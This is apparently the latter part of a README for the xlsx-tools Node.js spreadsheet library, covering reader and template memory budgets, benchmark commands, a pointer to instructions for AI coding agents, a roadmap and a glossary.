The packed shared string table is smaller than an array of strings. 1,000,000 different strings of about 60 characters use 50 MB, against 71 MB for an array of JS strings. Strings of 7 characters use 13 MB, against 33 MB. We measured both with `process.memoryUsage()` after a garbage collection. The limit counts 2 bytes for each character, so it is higher than the real use for text with Latin-1 characters only.

A file with many different strings needs memory for them. Set `maxSharedStringBytes` higher only when you have the memory. The tests read 200,000 rows with a 48 MB heap limit, with a fast and with a slow loop. In the slow loop, memory does not grow.

#### Memory of the reader for .xls files

An `.xls` file is a compound file. The reader does not load it. It keeps one file handle open and reads the sectors that it needs. These parts stay in memory. Each has a size and a hard limit.

| What | Size |
|---|---|
| Compound file header | 512 bytes |
| List of FAT sectors | 4 bytes for each FAT sector (65,536 FAT sectors use 256 KiB) |
| FAT | the whole FAT when it is 8 MiB or less (a file of 1 GiB or less with 512-byte sectors). Else one cached sector: 512 or 4,096 bytes |
| Sector list of the Workbook stream | 4 bytes for each sector of the stream, and at most the file size divided by 128 (512-byte sectors) |
| Read buffer | 64 KiB, one for each stream that is open |
| Visited sectors of one chain | 1 bit for each sector of the file, only while the reader builds one chain |
| Directory table, only while the file opens | 26 bytes for each entry |
| One record | one copy of 8,228 bytes at most, for a record that crosses a block |
| Shared strings | the packed table of `.xlsx` |
| Cell styles | 1 byte for each XF record (2 bytes while the reader loads them) |
| Sheet list | small |
| Row presence | 8 KiB |
| Sort window | 1,024 rows at most, with 256 cells each |
| Nested substreams | one counter |
| Bytes taken from the streams | one counter |
| Copy of a `Readable` | on disk |
| Text that the workbook gives out | one counter |
| Cell slots that the workbook gives out | one counter |

The reader walks each chain of the compound file one time: the directory, the Workbook stream, the MiniFAT and the mini stream. The work for a whole workbook is linear in the file size. This is true also for a damaged file with a chain that jumps between FAT sectors. A test file of 21.9 MB with such a chain opens in 50 ms.

The memory test reads 262,144 rows (4 sheets of 65,536 rows) with a 48 MB heap limit, with a fast and with a slow loop. With text in the cells, the heap after a garbage collection stays at 7.2 MB from the first sample to the last. With 65,536 shared strings it stays at 9.9 MB.

#### Memory of the reader for files with a password

The reader decrypts the blocks that it reads. These parts come on top of the memory for the same file without a password.

| What | Size |
|---|---|
| `.xlsx`: the `EncryptionInfo` stream, only while the file opens | 64 KiB at most |
| `.xlsx`: block buffers | 2 × 64 KiB for each open reader |
| `.xlsx` with agile encryption: the table of hashes | 16 bytes for each 64 KiB of the file, 512 KiB for 2 GiB |
| `.xlsx`: the list of the sectors | small for a file from Excel. For a file with sectors in a random order, 4 bytes for each sector: 16 MiB for 2 GiB |
| `.xls`: the key state and one copy of a block | 64 KiB and less than 1 KiB for each open `rows()` call |

#### Memory of the reader for .ods files

The reader never loads `content.xml`. It keeps these parts.

| What | Size |
|---|---|
| Sheet names and byte ranges | 4,096 sheets, 1,024 characters for each name |
| Names of hidden table styles, only during the open | 65,536 names, 4,194,304 characters |
| Names of cell styles and number formats, until the first read of rows with dates. Until the workbook closes, if all reads have `dates: false`. | 131,072 styles, 65,536 formats, 4,194,304 characters, for each of 2 parts |
| One block of input and the token that is not complete at its end | 64 KiB, and a token of up to 1 MiB |
| Row queue | one entry for each row element, and a pause when the entries hold 1,048,576 cell slots or 4,194,304 characters |
| Temporary file for many sheets | on disk, 4 GiB at most |

The open reads `content.xml` one time to find the sheets. The memory tests use a 48 MB heap limit. They read 262,144 rows of 10 cells, and 1,000,000 empty row elements. They read one row element with 30,000 repeats of 16,384 cells. They read 4,096 sheets in a loop.

#### Memory of the reader for HTML, SpreadsheetML and tab-separated text

These readers keep a few small tables and one block of text. Each has a size and a hard limit. A file with a bad value never makes the memory grow past a limit. It ends with an `XlsxReadError`.

| What | Size |
|---|---|
| Head for the format, the encoding and the byte order mark | 64 KiB, at open |
| Sheet ranges (the start and the end of each table or worksheet) | 16 bytes for each sheet (4,096 sheets use 64 KiB) |
| Sheet names (SpreadsheetML) | the names |
| Date styles (SpreadsheetML) | one short text for each style that shows dates |
| CSS classes (HTML) | one entry for each class that has a number format |
| Covered columns of a `rowspan` | 128 KiB, made when the first `rowspan` above 1 comes |
| One block of input and the tag that is not complete at its end | 64 KiB, and a tag of up to 1 MiB |
| Text that waits for a reference or a UTF-8 character at the end of a block | 33 characters at most |
| Text of one cell | the text |
| One row | the cells of the row |
| Row queue | the rows that one block makes, and a pause when the rows hold 1,048,576 cell slots (8 MiB) |
| Open tables | 16 small flags |
| XML nesting | one counter |
| Attributes of one tag | the attributes |
| UTF-16 text | a temporary UTF-8 file on disk |
| Bytes read | one counter |
| Text that the workbook gives out | one counter |
| Cell slots that the workbook gives out | one counter |

The pre-pass reads the file one time at open. It finds the sheets and, for SpreadsheetML, the styles. For SpreadsheetML it skips the content of each `Table` with a fast search, so the pass is cheap. `rows()` reads only the bytes of one sheet. Reading all sheets of a SpreadsheetML file reads each byte two times. An HTML file can have nested tables. The nesting has 16 levels at most. So reading all tables reads each byte 17 times at most. A UTF-16 file needs one more pass to make the temporary UTF-8 file.

A row with a value in the last column has 16,384 slots. The time to give out a row follows the number of slots, not the size of the input. The queue pause keeps the memory flat, and a caller that needs a hard cap counts the cells in its loop.

The memory tests read 262,144 rows of HTML and of SpreadsheetML with a 48 MB heap limit, with a fast and with a slow loop. The heap after a garbage collection does not grow from the first sample to the last. Other tests use a 32 MB heap limit. They read 100,000 rows with 10 cells each (1,000,000 tiny cells). They read a 50 MB `data:` URI. They read an unclosed comment, `<script>` and `<style>` of 40 MB. They read 100,000 nested `<div>` tags.

### Memory of templates

The numbers come from the bench box: Node.js 26, 1 CPU, 2 GB of memory, a JavaScript heap limit of 48 MB, version 0.28.0. The tests measure the live heap after a garbage collection.

| Test | Result |
|---|---|
| 1,000,000 rows into a template with a chart, a table and conditional formats | The peak of the heap is 25.8 MB. The live heap stays between 9.2 and 9.5 MB. |
| 200,000 rows into the same template | The fill completes in the heap limit. The live heap stays flat. |
| 100,000 rows into each of two areas, with a hidden name above the first area | The live heap stays flat. |
| The output stops for 400 ms in the middle of 200,000 rows | The live heap stays between 8.9 and 9.2 MB. The output queue holds 21,706 bytes at most. The caller writes no row while the output stops. |
| A template with 1,000,000 shared strings | The library never loads them. The live heap is 8.6 MB at most. |
| A template with 500,000 rows above the area | The live heap is 9.0 MB at most. |
| A template with 100,000 defined names | The live heap is 8.7 MB at most. |
| A template with 19,990 extra parts | The live heap is 22.9 MB. The zip directory of the template has about 800 bytes for each entry. |
| A template with 60,000 shared formula masters that are open at one time | The live heap is 36.3 MB at most, about 475 bytes for each master. It is 7.7 MB after the sheet. |
| A template row of 16,384 cells with formulas of 8,000 characters | `openTemplate` fails with `LIMIT`. The peak of the heap is 16.0 MB. |
| A cell tag with 30 MB of comments after it | The fill fails with `LIMIT`. The peak of the heap is 16.1 MB. |
| 100,000 cells, each with a small comment and a processing instruction | The fill completes. The live heap is 9.2 MB at most. |

Each test leaves no temporary file. The shared formula masters are the one part that grows with the template, up to the limit. See [Limits](#limits).

### Memory of the conversions

Each buffer that holds input has a limit. The limits are in [Limits](#limits).

| What stays in memory | Size |
|---|---|
| A piece of the input | 64 KiB |
| One CSV field, one CSV record, one JSON object | Each has a limit. |
| The start of a CSV file, for `delimiter: 'auto'` | 64 KiB. The detection uses the 64 KiB that it has |
| The text that waits for the destination | about 64 KiB, and one row |
| A batch of rows for the writer | Each batch has a limit. |

The reader and the writer keep their own tables. See [Memory of the reader](#memory-of-the-reader) and [Memory of the writer](#memory-of-the-writer).

### Run the benchmarks

| Command | What it measures |
|---|---|
| `node bench/compare/run.js ours 1000000` | Write, with the default style. Use `ours-styled` for a fill on each cell. |
| `node bench/compare/read.js all` | Read of `.xlsx` files. |
| `node bench/compare/read.js ours 1000000 plain` | Read of 1,000,000 rows, for the tables in Read speed. |
| `node bench/compare/read-xls.js all` | Read of `.xls` files. It needs `dist/`. |
| `node bench/compare/read-text.js all` | Read of HTML and SpreadsheetML files. It needs `dist/` and `bench/compare/node_modules`. |
| `node bench/compare/convert.js all 1000000` | The conversions. It needs `dist/` and `bench/compare/node_modules`. |
| `npm run bench -- 100000 writer` | Time and memory of the writer. |

To run the comparison with the other libraries:

```sh
npm run build
cd bench/compare
npm install
node all.js
bun all.js
```

## For AI agents

The package contains instructions for AI coding agents:

- [`skills/xlsx-tools/SKILL.md`](https://github.com/faber-eng/xlsx-tools/blob/main/skills/xlsx-tools/SKILL.md): how to use the library in your application. The npm package contains this file.
- [`AGENTS.md`](https://github.com/faber-eng/xlsx-tools/blob/main/AGENTS.md): how to work on this repository.

To use the skill with Claude Code, copy it into your project:

```sh
mkdir -p .claude/skills/xlsx-tools
cp node_modules/@faber-eng/xlsx-tools/skills/xlsx-tools/SKILL.md .claude/skills/xlsx-tools/
```

Other agents can read the same file. It is a Markdown file.

## Roadmap

### Done

- [x] Streaming `.xlsx` writer: styles, sheets, types, and the Go version
- [x] Step 1: formulas, links, dropdown lists and objects
- [x] Step 2: streaming `.xlsx` reader
- [x] Step 3: CSV and JSON conversion, and the command line tool
- [x] Step 4: `.xls` reader
- [x] Step 4b: HTML, XML and text files with an `.xls` name
- [x] Step 5: pictures
- [x] Step 6: charts
- [x] Step 6b: read formulas
- [x] Step 6c: column width rules and input encodings
- [x] Step 7: fill templates

### Next

- [x] Step 8: read `.ods` files
- [x] Step 9, first part: read files with a password
- [x] Step 9, second part: write files with a password
- [x] Step 9, third part: sheet protection
- [x] Step 9, fourth part: conditional formats
- [x] Step 9, fifth part: rich text in a cell
- [x] Step 9, sixth part: comments on cells
- [x] Speed pass and API review
- [ ] 1.0.0

Each step keeps the same flat memory.

```mermaid
flowchart TB
    subgraph p1["Phase 1: generate large Excel files"]
        direction LR
        done["Done<br/>Streaming writer, styles,<br/>sheets, types, Go version"] --> s1["1. Done: export gaps<br/>Formulas, links,<br/>dropdowns, objects"]
    end
    subgraph p2["Phase 2: read, write and convert"]
        direction LR
        s2["2. Done: streaming<br/>.xlsx reader"] --> s3["3. Done: CSV and JSON<br/>conversion, CLI"]
    end
    subgraph p3["Phase 3: sheet processing and generation"]
        direction LR
        s4["4. Done: .xls reader"] --> s4b["4b. Done: HTML and XML<br/>files named .xls"] --> s5["5. Done: images"] --> s6["6. Done: charts"] --> s6b["6b. Done: read formulas"] --> s6c["6c. Done: column width,<br/>input encodings"] --> s7["7. Done: fill templates"]
        s7 --> s8["8. Done: read .ods"] --> s9a["9. Done: read and write<br/>files with a password"] --> s9b["9. Done: sheet protection"] --> s9c["9. Done: conditional formats"] --> s9d["9. Done: rich text"] --> s9["9. Done: comments"] --> sp["Done: speed pass,<br/>API review"] --> s10["1.0.0"]
    end
    p1 --> p2 --> p3

    classDef finished fill:#257de0,stroke:#257de0,color:#ffffff
    classDef planned fill:#ffffff,stroke:#a8a8a8,color:#191919
    class done,s1,s2,s3,s4,s4b,s5,s6,s6b,s6c,s7,s8,s9a,s9b,s9c,s9d,s9,sp finished
    class s10 planned
    style p1 fill:#f6f6f6,stroke:#c2c2c2
    style p2 fill:#f6f6f6,stroke:#c2c2c2
    style p3 fill:#f6f6f6,stroke:#c2c2c2
```

Not planned: `.xlsb` and other old formats, writing `.xls`, pivot tables, a formula calculation engine, and the browser.

The full plan is in [`ROADMAP.md`](https://github.com/faber-eng/xlsx-tools/blob/main/ROADMAP.md) and at <https://xlsx-tools.faberengineering.tech/roadmap/>.

## Upgrade from an earlier version

Read [UPGRADING.md](https://github.com/faber-eng/xlsx-tools/blob/main/UPGRADING.md) for what to change in your code. Read [CHANGELOG.md](https://github.com/faber-eng/xlsx-tools/blob/main/CHANGELOG.md) for the full list of changes.

## Work on this repository

```sh
npm install
npm test                         # all tests, with the memory test
npm run examples:check           # checks the types in the examples
npm run bench -- 100000 writer   # measures time and memory
npm run build
```

See [AGENTS.md](https://github.com/faber-eng/xlsx-tools/blob/main/AGENTS.md).

## Words in this document

| Word | Meaning |
|---|---|
| Stream | Data that moves in parts. The library writes each part and then forgets it. |
| `Writable` | A Node.js object that receives a stream, for example a file or an HTTP response. |
| Escape | Change `<`, `>`, `&` and quotes to codes, so that text cannot change the HTML. |
| Page | A group of rows that your code reads from the database in one query. |
| Workbook file | A file that the reader opens: `.xlsx`, `.xls`, `.ods`, an HTML table, a SpreadsheetML 2003 file or tab-separated text. |
| Peak RSS | The largest amount of memory that the process holds during an action. |
| Cell slot | One place in a row, from column A to the last cell of the row. The empty cells before a cell also use slots. |
| BIFF8 | The binary format of Excel 97-2003 `.xls` files. |
| SpreadsheetML | The XML format of Excel "XML Spreadsheet 2003" files. |

## License

MIT. See [LICENSE](https://github.com/faber-eng/xlsx-tools/blob/main/LICENSE). The text decoders use the index tables of the WHATWG Encoding Standard. See [THIRD_PARTY_NOTICES.md](https://github.com/faber-eng/xlsx-tools/blob/main/THIRD_PARTY_NOTICES.md).
